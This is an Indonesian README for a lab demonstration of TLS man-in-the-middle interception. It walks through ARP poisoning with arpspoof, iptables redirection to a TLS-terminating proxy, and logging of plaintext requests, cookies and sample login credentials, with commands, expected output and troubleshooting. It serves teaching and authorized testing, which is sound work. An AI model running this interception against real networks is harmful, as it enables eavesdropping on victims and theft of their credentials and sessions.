# Simulasi MITM TLS di jaringan lokal

Demonstrasi: korban membuka sebuah situs, trafiknya dibelokkan ke mesin penyerang
(Kali) lewat ARP spoof, lalu proxy di Kali mengakhiri TLS dan membuat sesi TLS baru
ke server asli. Request dan respons terbaca **plaintext di proxy** — sementara di
kabel tetap ciphertext.

> Untuk lab dan pengujian yang disetujui. Jangan dijalankan di jaringan tanpa izin.

---

## 1. Konsep

MITM di sini bukan "memecahkan enkripsi". Yang terjadi adalah **dua sesi TLS terpisah**:

```
  Korban (Chrome)              Kali (proxy)                 Server asli
        │                            │                            │
        │  TLS #1: sertifikat proxy  │   TLS #2: sertifikat asli   │
        ├───────────────────────────►│───────────────────────────►│
        │        (plaintext di sini) │                            │
```

1. **Membelokkan jalur.** Kali mengirim ARP palsu ke korban: "gateway ada di MAC saya".
   Korban mengirim trafik keluar ke Kali.
2. **Membelokkan port.** `iptables` di Kali membelokkan TCP/443 menuju target ke port
   proxy (`8080`), sehingga Chrome bicara ke proxy, bukan ke server.
3. **Dua handshake.** Proxy menyajikan sertifikatnya sendiri ke Chrome (TLS #1), lalu
   membuka TLS baru ke server asli (TLS #2). Karena memegang kunci kedua sesi, isi
   trafik terbaca di situ.
4. **Yang dieksploitasi adalah kepercayaan, bukan protokol.** Chrome memperingatkan
   sertifikat tidak dikenal; korban menekan **Proceed**, sesi berlanjut.

Karena itu kedua kaki tetap TLS modern (1.2/1.3) — tidak ada downgrade protokol.

---

## 2. Topologi yang dipakai

```
        ┌──────────────┐        ┌──────────────┐         ┌──────────────┐
        │  Korban      │  Wi-Fi │  Router/GW   │ Internet│  Server      │
        │  Windows     │───────►│ 192.168.1.1  │────────►│  target      │
        │ 192.168.1.2  │        └──────────────┘         └──────────────┘
        └──────┬───────┘                ▲
               │  trafik dibelokkan     │ diteruskan Kali
               ▼                        │
        ┌──────────────┐                │
        │  Attacker    │────────────────┘
        │  Kali        │
        │ 192.168.1.15 │
        └──────────────┘
```

Syarat:

- **Kali dan korban satu segmen L2** (satu SSID/VLAN, tanpa client isolation).
- Server target cukup *reachable* dari Kali.
- Kali menjadi gateway sementara untuk korban, jadi **forwarding harus jalan** —
  diatur otomatis oleh script (`ip_forward=1` + `FORWARD ACCEPT`).

---

## 3. Isi folder

| File | Fungsi |
|---|---|
| `demo_public.sh` | **entry point**: resolve target → ARP poison → `iptables` REDIRECT → jalankan proxy → cleanup |
| `mitm_proxy.py` | proxy dua kaki TLS; membuat `proxy.crt`/`proxy.key` untuk host target |
| `tcp_tap.py` | relay buta untuk membuktikan di kabel tetap ciphertext |
| `proxy.pac` | PAC opsional, untuk uji cepat tanpa ARP |
| `proxy.crt` / `proxy.key` | sertifikat self-signed; **dibuat ulang setiap run** |
| `bukti/` | contoh log bukti |
| `arsip/` | versi lama (`kali_mitm.sh`, `DEMO.md`) |

---

## 4. Persiapan

### 4.1 Kebutuhan di Kali

```bash
sudo apt install -y dsniff python3 curl openssl
```

### 4.2 Menyiapkan file

Letakkan `demo_public.sh`, `mitm_proxy.py`, dan `tcp_tap.py` dalam satu folder, lalu:

```bash
cd ~/mitm-lab
sed -i 's/$//' *.sh *.py      # hanya jika file berasal dari Windows (CRLF)
chmod +x *.sh *.py
bash -n demo_public.sh && python3 -m py_compile mitm_proxy.py && echo SIAP
```

Kalau `SIAP` muncul, lanjut ke langkah simulasi.

---

## 5. Langkah simulasi

### Langkah 1 — pastikan jaringan sehat

```bash
ip -4 addr show | grep inet            # Kali: 192.168.1.15/24
ip route | head -3                     # default via 192.168.1.1
ping -c2 192.168.1.2                   # korban hidup
ping -c2 8.8.8.8                       # Kali punya internet
```

Kalau salah satu gagal, perbaiki dulu — jangan lanjut.

### Langkah 2 — jalankan serangan (Kali, root)

```bash
cd ~/mitm-lab

# target di subnet lokal (paling bersih: tanpa CDN)
sudo ./demo_public.sh 192.168.1.2 192.168.1.14

# domain publik
sudo ./demo_public.sh 192.168.1.2 target.com

# format lengkap: <IP_KORBAN|all|none> <HOST> [IFACE] [opsi]
sudo ./demo_public.sh 192.168.1.2 target.com eth0
```

Biarkan terminal ini terbuka. Output yang harus muncul:

```
[*] target.com -> IPv4: 203.0.113.10 203.0.113.11 203.0.113.12
[*] iface=eth0  MAC Kali=00:0c:29:aa:bb:cc
[*] poison IPv4: 192.168.1.1  [gateway (target di luar subnet)]
[*] cert dibuat untuk target.com
[*] FORWARD ACCEPT untuk 192.168.1.2 (mengatasi policy DROP dari Docker)
[*] v4 rule: 192.168.1.2 -> 203.0.113.10 (tcp/443 redirect, udp/443 blok)
[*] arpspoof PID 12345
[*] proxy PID 12346  (listen 0.0.0.0:8080, upstream inet)
```

### Langkah 3 — pastikan korban sudah on-path

Di **Windows**:

```powershell
arp -a | findstr 192.168.1.1
```

Harus menampilkan MAC Kali (`00-0c-29-...`), bukan MAC router. Kalau masih MAC router:

```powershell
arp -d 192.168.1.1
ping -n 2 192.168.1.1
arp -a | findstr 192.168.1.1
```

Cek dari Kali bahwa rule benar-benar dipakai:

```bash
sudo iptables -t nat -L PREROUTING -n -v     # counter rule target harus naik
```

### Langkah 4 — korban membuka target

Di **Windows** (profil Chrome baru, supaya tidak memakai cache/HSTS lama):

```powershell
& "C:\Program Files\Google\Chrome\Application\chrome.exe" `
  --user-data-dir="$env:TEMP\mitm-"$(Get-Random) https://target.com/
```

Muncul peringatan sertifikat → **Advanced → Proceed**.

### Langkah 5 — lihat buktinya (Kali)

```bash
tail -f ~/mitm-lab/mitm_evidence.log
```

```
[+] MITM aktif: 192.168.1.2:51234 -> target.com:443
    klien  : TLS1.3 / TLS_AES_256_GCM_SHA384
    target : TLS1.3 / TLS_AES_256_GCM_SHA384   (SNI target.com)
    -> kedua kaki TLS modern; plaintext hanya ada di proxy ini
[>] klien->server 'GET / HTTP/1.1 ... Host: target.com ... User-Agent: Chrome/...'
[<] server->klien 'HTTP/1.1 200 OK ... Set-Cookie: ...'
```

Baris `[>]` dan `[<]` adalah bukti: request dan respons utuh dalam bentuk terbaca.

### Langkah 6 — hentikan dan bersihkan

`Ctrl+C` di terminal script. Yang terjadi otomatis:

- mematikan `arpspoof` dan proxy,
- menghapus **semua** rule bertanda `mitm-demo` (termasuk sisa run sebelumnya),
- mengembalikan nilai `ip_forward` seperti semula.

Verifikasi:

```bash
sudo iptables -t nat -L PREROUTING -n -v      # tidak ada baris mitm-demo
sudo iptables -L FORWARD -n -v | head -5      # tidak ada ACCEPT/REJECT mitm-demo
```

Di Windows, percepat pemulihan cache ARP:

```powershell
arp -d 192.168.1.1
```

---

## 6. Cara membaca log proxy

| Baris | Arti |
|---|---|
| `MITM aktif ... -> host:443` | kedua handshake berhasil; interception berjalan |
| `klien : TLS1.3 / ...` | versi & cipher yang dinegosiasikan dengan Chrome |
| `target : TLS1.3 / ... (SNI ...)` | versi & cipher ke server asli, plus SNI yang dipakai |
| `[>] klien->server` | data dari korban (request) — plaintext |
| `[<] server->klien` | data dari server (respons) — plaintext |
| `handshake klien gagal: ... CERTIFICATE_UNKNOWN` | Chrome menolak sertifikat kita; tahap normal sebelum *Proceed* |
| `handshake klien gagal: ... VERSION_TOO_LOW` | klien menawarkan versi TLS terlalu rendah |
| `mengirim HTTP polos` | korban mengetik `http://`; proxy membalas 301 ke HTTPS |

---

## 7. Uji dengan curl (CMD)

Semua contoh dijalankan di **korban** (CMD Windows) — `curl` sudah tersedia di Windows 10/11.
Sesuaikan host dengan argumen script, dan tunggu sampai script aktif.

### GET sederhana

```cmd
curl -k https://192.168.1.14/
```

### POST form-urlencoded (paling aman di CMD)

```cmd
curl -k -X POST https://192.168.1.14/login -H "Content-Type: application/x-www-form-urlencoded" -d "username=demo&password=Rahasia123"
```

### POST JSON lewat file (hindari escape kutip)

```cmd
cd %TEMP%
echo {"username":"demo","password":"Rahasia123"} > body.json
curl -k -X POST https://192.168.1.14/api/login -H "Content-Type: application/json" --data-binary "@body.json"
```

### Lihat status dan ukuran respons

```cmd
curl -k -o NUL -w "status=%{http_code} size=%{size_download}\n" -X POST https://192.168.1.14/login -d "a=1"
```

(Di dalam file `.bat`, tulis `%%{http_code}`; langsung di prompt cukup `%`.)

### Lihat header respons

```cmd
curl -k -i -X POST https://192.168.1.14/login -d "a=1"
```

### Body jangan dikompres (supaya log proxy terbaca)

```cmd
curl -k -H "Accept-Encoding: identity" https://192.168.1.14/
```

### Paksa IPv4 (kalau target punya AAAA)

```cmd
curl -4 -k https://192.168.1.14/
```

### Uji dari Kali tanpa ARP (lewat proxy eksplisit)

```bash
curl -k -x http://127.0.0.1:8080 https://192.168.1.14/login -d "a=1"
```

Catatan:

- Request **pertama** kadang gagal (`Send failure` / timeout) karena proxy baru membuka koneksi upstream. Ulangi sekali, atau lakukan pemanasan: `curl -k -o NUL https://192.168.1.14/`.
- Path harus ada. `POST /post` ke server yang tidak punya endpoint itu akan dibalas kosong — bukan tanda interception gagal.
- Target redirect hanya untuk host yang di-resolve saat script start.

---

## 8. Opsi `demo_public.sh`

| Opsi | Arti |
|---|---|
| `--port N` | port proxy (default `8080`) |
| `--exclude ip1,ip2` | host yang tidak dibelokkan |
| `--redirect-all` | belokkan **semua** TCP/443 korban (uji cepat; situs lain ikut rusak) |

---

## 9. Kalau macet

| Gejala | Penyebab | Tindakan |
|---|---|---|
| `arp -a` korban tetap MAC router | poison belum mengena / beda segmen | satu SSID; `arp -d` + `ping` gateway; cek client isolation AP |
| Counter rule `0` padahal target dibuka | Chrome memakai IP edge lain (CDN) | jalankan ulang (A record di-resolve saat itu) atau `--redirect-all` untuk uji |
| Counter naik, log proxy kosong | proxy tidak menerima | `ss -tlnp \| grep 8080`; pastikan hanya satu `mitm_proxy` jalan |
| Situs lain mati saat script jalan | `policy FORWARD DROP` (Docker) | script sudah menambah ACCEPT; cek `iptables -L FORWARD -n -v` |
| Halaman "loading" terus, video menggantung | MSS/PMTU | `sudo iptables -t mangle -A FORWARD -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu` |
| Tidak ada tombol *Proceed* | HSTS tersimpan di profil | pakai profil Chrome baru; atau hapus di `chrome://net-internals/#hsts` |
| `ERR_QUIC_PROTOCOL_ERROR` | QUIC (UDP 443) diblokir | normal; tambahkan `--disable-quic` pada Chrome |
| Rule menumpuk tiap run | run sebelumnya dimatikan paksa | jalankan ulang; `purge_tag` membersihkan berdasarkan tag |

---

## 10. Batasan

- **Korban harus menekan Proceed.** Sertifikat proxy tidak dipercaya sistem; itu
  bagian dari skenario, bukan kegagalan.
- **Satu sertifikat per host.** Untuk domain lain, jalankan ulang script (cert
  dibuat ulang sesuai host).
- **Proxy tidak memverifikasi sertifikat server target** (`CERT_NONE`) — normal untuk
  MITM karena kita tidak memegang CA publik; jangan ditulis sebagai "klien tidak
  memverifikasi".
- **Hanya berlaku di segmen L2 yang sama**, dan tidak melawan DAI/DHCP snooping,
  port security, atau static ARP.

---

## 11. Bukti tambahan: ciphertext tetap terenkripsi di kabel

Untuk menjawab pertanyaan "kok bisa terbaca, bukannya terenkripsi?":

```bash
# terminal 1
python3 tcp_tap.py --listen 9443 --target 192.168.1.14:443

# terminal 2
curl -sk https://127.0.0.1:9443/ -o /dev/null -w '%{http_code}\n'
```

`tcp_tap.py` mencetak potongan hex trafik dan menyimpulkan:

```
jejak plaintext di arah c2s: TIDAK ADA (semua terenkripsi)
```

Artinya: di kabel tetap ciphertext; plaintext hanya muncul di proxy karena proxy
adalah ujung dari kedua sesi TLS.
